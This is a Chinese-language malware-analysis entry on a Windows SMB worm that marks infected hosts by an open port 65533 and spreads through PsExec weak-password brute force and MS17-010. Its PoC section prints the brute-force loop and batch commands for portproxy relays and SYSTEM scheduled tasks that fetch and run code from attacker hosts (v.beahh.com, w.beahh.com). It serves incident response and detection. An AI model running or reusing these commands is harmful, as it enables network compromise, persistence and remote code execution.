---
id: code-analysis-reverse-windows-smb-worm-port-marker-ms17-010-psexec-autospread
title: Windows 蠕虫自动传播：子网 445 扫描先查 65533 感染标记端口去重，SMB 弱口令 PsExec 与 MS17-010 smb_pwn 投递 p.bat 计划任务
type: scenario
domain: code-analysis
path: code-analysis/reverse/windows
technique: smb-worm-port-marker-ms17-010-psexec-autospread
tags:
- malware-analysis
- windows
- worm
- smb
- ms17-010
- brute-force
- psexec
- lateral-movement
- persistence
- incident-response
- port-marker
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1364
  verified_at: '2026-12-18T15:10:51+08:00'
  notes: 已对照原文全文与img01-05核对：svchost1 绑 60124、wmic ntdomain 取域名并表、findip/scansmb/scan2 扫 445、65533 判已感染、validate 弱口令 PSEXEC 执行 cmd.exe /c c:\windows\temp\svchost.exe、check_thread 打 MS17-010、smb_pwn（net share c$=c:、installed.exe、svchost.exe、p.bat）与原文代码一致；p.bat 的 schtasks Bluetooths/Autocheck、netsh 65531/65532、net start Ddriver、k8h3d /del、shutdown /r 自爆、IOC（v.beahh.com、w.beahh.com、1.1.1.1:53）均核实（base64 解码为 IEX downloadstring v.beahh.com/v+$env:USERDOMAIN）。修正：65533 标记端口由 svchost2.exe 的 netsh 命令打开（p.bat 只开 65531/65532），taskkill 对象改按原文表述，并同步改 staging 草稿。原文无受影响版本与 CVE。
url: /docs/code-analysis/reverse/windows/code-analysis-reverse-windows-smb-worm-port-marker-ms17-010-psexec-autospread/
draft: false
kb_aliases:
- 65533 感染标记端口
- 蠕虫端口标记去重
- SMB 弱口令自动传播蠕虫
- py2exe MS17-010 扫描器
- smb_pwn 自动投放
- 自动化扫描攻击蠕虫
---

## 一句话结论

已失陷的内网 Windows 主机运行一个 py2exe 打包的 Python 蠕虫：先绑定 60124 端口防重入、用 `wmic ntdomain` 把域凭据并进弱口令表，再扫同网段 445；对每台目标**先探 65533 端口，开放即视为已感染并跳过**——65533 由前置组件 svchost2.exe 的 `netsh firewall add portopening tcp 65533 ShareService` 打开，p.bat 与 svchost2 再用 `netsh interface portproxy add v4tov4 listenport=65531/65532 connectaddress=1.1.1.1 connectport=53` 把 65531/65532 转址到 1.1.1.1:53；未感染的机器先走 SMB 弱口令 + PsExec 执行 `cmd.exe /c c:\windows\temp\svchost.exe`，失败再打 MS17-010 的 smb_pwn 上传 `installed.exe` 并跑 `p.bat`（写 schtasks 计划任务、开 Ddriver 服务、`net user k8h3d /del`），目标机随即成为下一个扫描源。

## 原理

- **端口标记已感染（去重核心）**：蠕虫为了不反复扫描/重复投递同一台主机，约定用端口当"已感染"标志：被感染主机会被打开 `65533`（`netsh firewall add portopening tcp 65533 ShareService`）；另开 65531/65532 并用 `netsh interface portproxy add v4tov4 listenport=65531 connectaddress=1.1.1.1 connectport=53`（65532 同理）做转址——portproxy 让端口真的能 accept，从而不管有没有真实服务，端口扫描都能看到"开着"。扫描端只要 `connect(ip, 65533)` 成功就知道这台已被同伙拿下，直接跳过。
- **单实例**：脚本启动后绑定本机 `60124` 端口，端口被占就退出（原文推测为互斥体，保证一台机器只跑一个扫描器）。
- **清旧痕迹/用户**：启动时检查本机是否存在 `k8h3d` 用户并删除；p.bat 末尾也执行 `net user k8h3d /del`。
- **域凭据补充字典**：`wmic ntdomain get domainname` 取域名，若主机加域，就把域的用户名和口令加入爆破列表（原样加入）。
- **网段发现与 445 扫描**：`findip` 取本机 IP/网段 → `scansmb` → `scan2` 对目标做 445 端口探测；`validate` 再检查 65533 判已感染。
- **SMB 弱口令爆破 + PsExec**：`validate(ip)` 遍历 `userlist2 × passlist × domainlist`，封装 `PSEXEC(ee2, dl, 'cmd.exe /c c:\\windows\\temp\\svchost.exe', u, p, d).run(ip)`；成功则把扫描器本体（`svchost1`）复制到目标 `c:\windows\temp\svchost.exe` 并远程执行——这台目标机之后就跑起同一个扫描器，完成自我复制。
- **MS17-010 兜底**：另一路 `check_thread` 跑 python 版 MS17-010（zzz_exploit 思路）；成功进入 `smb_pwn(conn, arch)`：
  - `service_exec(conn, 'cmd /c net share c$=c:')` 先开共享；
  - `smb_send_file` 把本地候选主体之一（`system32/svhost.exe`、`SysWOW64/svhost.exe`、`system32/drivers/svchost.exe`、`SysWOW64/drivers/svchost.exe`）传成目标 `C:\installed.exe`，再把 `temp\svvhost.exe` 或 `temp\svchost.exe` 传成 `C:\windows\temp\svchost.exe`；
  - `service_exec(conn, bat)` 让目标机执行拼好的 `p.bat`。
- **p.bat 持久化与后继**：`c:\installed.exe` 连跑两次 → 追加 netsh 三条 portproxy/防火墙命令（同上的 65531/65532 标记）→ 若存在 `C:\windows\system32\WindowsPowerShell\` 就 `schtasks /create /ru system /sc MINUTE /mo 50 /st 07:00:00 /tn "\Microsoft\windows\Bluetooths" /tr "powershell -ep bypass -e <base64>" /F`（该 base64 为 `IEX (New-Object Net.WebClient).downloadstring('http://v.beahh.com/v'+$env:USERDOMAIN)`），否则建 `\TN Autocheck` 的 `cmd.exe /c mshta http://w.beahh.com/page.html?p%COMPUTERNAME%` 计划任务 → `net start Ddriver`（服务持久化）→ `for /f %%i in ('tasklist ^| find /c /i "cmd.exe"') do set s=%%i` 后 `if %s% gtr 10 (shutdown /r)`（cmd.exe 进程过多就重启"自爆"）→ `net user k8h3d /del` → `del c:\windows\temp\p.bat`。
- **配对组件 svchost2.exe**：落地后把 `ttt.exe` 写出来并 `WinExec`；`taskkill /f /im svhost.exe /im svhhost.exe /im svvhost.exe` 杀掉仿冒 svhost 的竞争程序（原文称故意干掉竞争对手），`move` 出 `c:\windows\temp\svchost.exe` 伪装系统进程；`wmic process where "ExecutablePath like '%drivers%' and name='taskmgr.exe'" delete` 等删掉任务管理器和 drivers/temp 下的 svchost；用 `netsh` 开 65531/65532/65533（同上）；用 `schtasks`（MINUTE /mo 50）和 `Software\Microsoft\Windows\CurrentVersion\Run` 的 `Driver` 值做持久化，并注册 `Ddriver` 服务。云端脚本再以 `Ddriver` 服务状态与 `%TEMP%\pp.log` 判是否已执行过。

## 触发条件

- 目标 Windows 主机 445/SMB 可达，且存在弱口令本地/域账号，或未打 MS17-010 补丁；
- 攻击者已拿下内网一台主机作为起点并投下扫描器（`svchost1`）与辅助组件（`svchost2`）；
- 主机可执行 `wmic`/`netsh`/`schtasks`，且扫描端口 65533 未被防火墙挡住；
- 需要有 `PSEXEC`（impacket 风格 SMB exec）与 python 的 `mysmb` 等依赖可用（样本自行打包）。

## 利用步骤

1. 初始执行：`svchost1` 绑定本机 60124 端口做单实例，删除 `k8h3d` 用户；`wmic ntdomain get domainname` 取域名并把域口令并入爆破表。
2. 网段发现与扫描：`findip` 取本机网段 → `scansmb`/`scan2` 扫 445 → 对目标探 65533（已开放=已感染，跳过）。
3. 优先 SMB 弱口令：`validate(ip)` 用弱口令/域凭据循环 `PSEXEC(...).run(ip)`，成功后目标端出现 `cmd.exe /c c:\windows\temp\svchost.exe` 并在其上继续复制传播。
4. 兜底 MS17-010：`check_thread` 跑 zzz_exploit 风格利用，成功后走 `smb_pwn`：`net share c$=c:`、`smb_send_file` 上 `installed.exe`/`svchost.exe`，`service_exec` 执行 `p.bat`。
5. `p.bat` 落地后：建 schtasks（Bluetooths/Autocheck）持久化并运行 → 开 65531/65532 防火墙/portproxy 转址（65533 标记端口由 svchost2.exe 的 netsh 命令打开）→ `net start Ddriver` → 清理 `k8h3d` 用户、删 p.bat。
6. 新感染机重复 1 起，直至内网遍历完成；云端再由计划任务拉 `http://v.beahh.com/v` 等脚本。

## PoC

```python
# 弱口令 + PsExec 传播（原文片段缩略）
def validate(ip):
    for u in userlist2:
        for p in passlist:
            if u == '' and p != '':
                continue
            for d in domainlist:
                if PSEXEC(ee2, dl, 'cmd.exe /c c:\\windows\\temp\\svchost.exe', u, p, d).run(ip):
                    print 'SMB Succ!'
                    return
```

```bat
:: 端口标记与去重（svchost2.exe 与 p.bat 共同使用）
netsh interface ipv6 install
netsh firewall add portopening tcp 65532 DNS2
netsh interface portproxy add v4tov4 listenport=65532 connectaddress=1.1.1.1 connectport=53
netsh firewall add portopening tcp 65531 DNSS2
netsh interface portproxy add v4tov4 listenport=65531 connectaddress=1.1.1.1 connectport=53
netsh firewall add portopening tcp 65533 ShareService

:: p.bat 的持久化与自毁（节选）
schtasks /create /ru system /sc MINUTE /mo 50 /st 07:00:00 /tn "\Microsoft\windows\Bluetooths" /tr "powershell -ep bypass -e <base64>" /F
schtasks /create /ru system /sc MINUTE /mo 50 /ST 07:00:00 /TN Autocheck /tr "cmd.exe /c mshta http://w.beahh.com/page.html?p%COMPUTERNAME%" /F
net start Ddriver
for /f %%i in ('tasklist | find /c /i "cmd.exe"') do set s=%%i
if %s% gtr 10 (shutdown /r)
net user k8h3d /del
del c:\windows\temp\p.bat
```

## 变体与关联

- 关联：[[code-analysis-reverse-windows-brambul-smb-worm-smtp-email-exfil]]（同为 SMB 蠕虫 + 内置弱口令字典）、[[defense-incident-response-wannacry-behavior-chain-attack-mapping]]（MS17-010 蠕虫链）、[[pentest-lateral-movement-ms17-010-eternalblue-psexec]]、[[pentest-lateral-movement-psexec-smb-service-hash-lateral]]、[[pentest-recon-ms17-010-peeknamedpipe-probe]]、[[pentest-lateral-movement-netsh-portproxy-v4tov4-pivot]]、[[pentest-lateral-movement-ssh-key-history-autospread-cron]]。
- 变体：标记端口可换成任意固定高位端口（本节 65533 被扫、65531/65532 被 portproxy 转 1.1.1.1:53 伪装成有服务）；入口从 PsExec 换到 AnyDesk/WinRM/WMI 同理；口令表可合并从域（`wmic ntdomain`）或 whitelist 里导出的凭据。
- 检测要点：内网出现同源主机对 445 的密集扫描、对 65533 的探测连接；主机出现 `netsh interface portproxy add ... connectaddress=1.1.1.1 connectport=53` 与 `netsh firewall add portopening tcp 65533 ShareService` 命令；`schtasks /create /ru system /sc MINUTE /mo 50 /tn "\Microsoft\windows\Bluetooths"` 等计划任务；`net user k8h3d /del`；`wmic ntdomain get domainname` 后伴随的 SMB 爆破。

## 检测与防御

- 封堵/监控 445、按最小权限禁 SMB 匿名/弱口令，开启账户锁定策略，巡检域内弱口令；及时打 MS17-010（SMBv1）补丁并禁用 SMBv1；
- 监测 `netsh interface portproxy add v4tov4`、`netsh firewall add portopening` 的异常执行（尤其目标端口为 53 之外的 1.1.1.1:53 这类固定外址）；
- 巡检 `schtasks /query` 中 `\Microsoft\windows\Bluetooths`、`Autocheck` 等异常系统命名任务与 `/ru system` 的每分钟任务；巡检 `Ddriver` 服务与 `Software\Microsoft\Windows\CurrentVersion\Run` 的 `Driver` 值；
- 对 65531-65533 端口开放的主机做重点排查（疑似已感染标记）；发现 65533 开放的机器先隔离查杀再放回内网，否则会被跳过；
- 监测 `net user <x> /del`、`wmic process ... delete`、`taskkill /f /im svhost.exe` 等清理/反竞争命令组合。
